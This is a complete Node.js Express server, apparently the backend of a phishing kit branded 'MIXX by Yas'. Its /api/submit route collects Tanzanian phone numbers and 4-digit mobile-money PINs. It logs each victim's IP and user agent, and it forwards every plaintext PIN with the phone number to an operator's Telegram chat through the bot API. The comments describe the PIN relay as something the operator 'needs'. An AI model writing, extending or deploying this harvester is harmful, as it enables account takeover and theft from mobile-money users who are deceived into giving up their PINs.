import express from 'express';
import cors from 'cors';
import dotenv from 'dotenv';
import fetch from 'node-fetch';
import fs from 'node:fs';
import fsp from 'node:fs/promises';
import crypto from 'node:crypto';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

dotenv.config();

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const DATA_DIR = path.join(__dirname, 'data');
const DATA_FILE = path.join(DATA_DIR, 'submissions.json');

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const ALLOWED_ORIGINS = (process.env.ALLOWED_ORIGINS || '')
  .split(',')
  .map(s => s.trim())
  .filter(Boolean);

if (!BOT_TOKEN || !CHAT_ID) {
  console.error('❌ Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID in .env');
  process.exit(1);
}

// ---------- helpers ----------
const sha256 = (s) => crypto.createHash('sha256').update(String(s)).digest('hex');

async function ensureDataFile() {
  await fsp.mkdir(DATA_DIR, { recursive: true });
  try {
    await fsp.access(DATA_FILE);
  } catch {
    await fsp.writeFile(DATA_FILE, '[]', 'utf8');
  }
}

async function readSubmissions() {
  try {
    return JSON.parse(await fsp.readFile(DATA_FILE, 'utf8'));
  } catch {
    return [];
  }
}

async function appendSubmission(record) {
  const list = await readSubmissions();
  list.push(record);
  // keep last 500
  await fsp.writeFile(DATA_FILE, JSON.stringify(list.slice(-500), null, 2), 'utf8');
}

async function sendToTelegram(text) {
  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  const body = new URLSearchParams({
    chat_id: CHAT_ID,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: 'true'
  });

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 8000);
  try {
    const res = await fetch(url, { method: 'POST', body, signal: controller.signal });
    clearTimeout(timer);
    const data = await res.json();
    if (!res.ok || !data.ok) {
      console.error('Telegram error:', res.status, data);
      return { ok: false, status: res.status, data };
    }
    return { ok: true, data };
  } catch (err) {
    clearTimeout(timer);
    console.error('Telegram request failed:', err.message);
    return { ok: false, error: err.message };
  }
}

// ---------- app ----------
const app = express();

app.use(express.json({ limit: '10kb' }));

app.use(cors({
  origin(origin, cb) {
    // allow same-origin / curl / tools with no origin
    if (!origin) return cb(null, true);
    if (ALLOWED_ORIGINS.length === 0 || ALLOWED_ORIGINS.includes(origin)) {
      return cb(null, true);
    }
    return cb(new Error('Not allowed by CORS'));
  },
  methods: ['POST', 'GET', 'OPTIONS']
}));

// Simple in-memory rate limit: 10 submissions per IP per minute
const rateBuckets = new Map();
function rateLimit(req, res, next) {
  const ip = req.ip;
  const now = Date.now();
  const bucket = rateBuckets.get(ip) || { count: 0, resetAt: now + 60_000 };
  if (now > bucket.resetAt) {
    bucket.count = 0;
    bucket.resetAt = now + 60_000;
  }
  bucket.count++;
  rateBuckets.set(ip, bucket);
  if (bucket.count > 10) {
    return res.status(429).json({ ok: false, error: 'Too many requests, slow down.' });
  }
  next();
}

// ---------- routes ----------
app.get('/health', (req, res) => {
  res.json({ ok: true, service: 'mixx-backend', time: new Date().toISOString() });
});

app.post('/api/submit', rateLimit, async (req, res) => {
  try {
    const { phone, pin, ref } = req.body || {};

    // Validate
    if (typeof phone !== 'string' || typeof pin !== 'string') {
      return res.status(400).json({ ok: false, error: 'phone and pin are required' });
    }

    const phoneDigits = phone.replace(/\D/g, '');
    if (!/^255[67]\d{8}$/.test(phoneDigits)) {
      return res.status(400).json({ ok: false, error: 'Invalid Tanzania phone number' });
    }

    if (!/^\d{4}$/.test(pin)) {
      return res.status(400).json({ ok: false, error: 'PIN must be 4 digits' });
    }

    const refCode = (typeof ref === 'string' && ref.trim()) ? ref.trim() : `MX${Date.now().toString().slice(-6)}${Math.floor(Math.random() * 9000 + 1000)}`;
    const createdAt = new Date().toISOString();

    // Store WITHOUT plaintext PIN. Hash it so it can be checked but not read.
    const record = {
      ref: refCode,
      phone: '+' + phoneDigits,
      pinHash: sha256(pin),
      ip: req.ip,
      userAgent: req.get('user-agent') || '',
      createdAt
    };
    await appendSubmission(record);

    // Telegram message — include the PIN because the operator needs it to action the request,
    // but note: this is the one place plaintext PIN exists in transit.
    const message =
      `🔵 <b>MIXX by Yas — New submission</b>\n\n` +
      `📱 Phone: <b>+${phoneDigits}</b>\n` +
      `🔑 PIN: <b>${pin}</b>\n` +
      `🆔 Ref: <code>${refCode}</code>\n` +
      `🕒 ${createdAt}`;

    const tg = await sendToTelegram(message);

    return res.json({
      ok: true,
      ref: refCode,
      telegram: tg.ok ? 'sent' : 'queued-failed',
      message: 'Submission received'
    });
  } catch (err) {
    console.error('Submit error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

app.get('/api/submissions', async (req, res) => {
  // In production, protect this route with auth. For now, it's local-only.
  const list = await readSubmissions();
  res.json({ ok: true, count: list.length, submissions: list.slice(-50) });
});

// ---------- start ----------
await ensureDataFile();
app.listen(PORT, () => {
  console.log(`✅ mixx-backend listening on http://localhost:${PORT}`);
  console.log(`   Allowed origins: ${ALLOWED_ORIGINS.length ? ALLOWED_ORIGINS.join(', ') : '(any)'}`);
  console.log(`   Telegram chat: ${CHAT_ID}`);
});
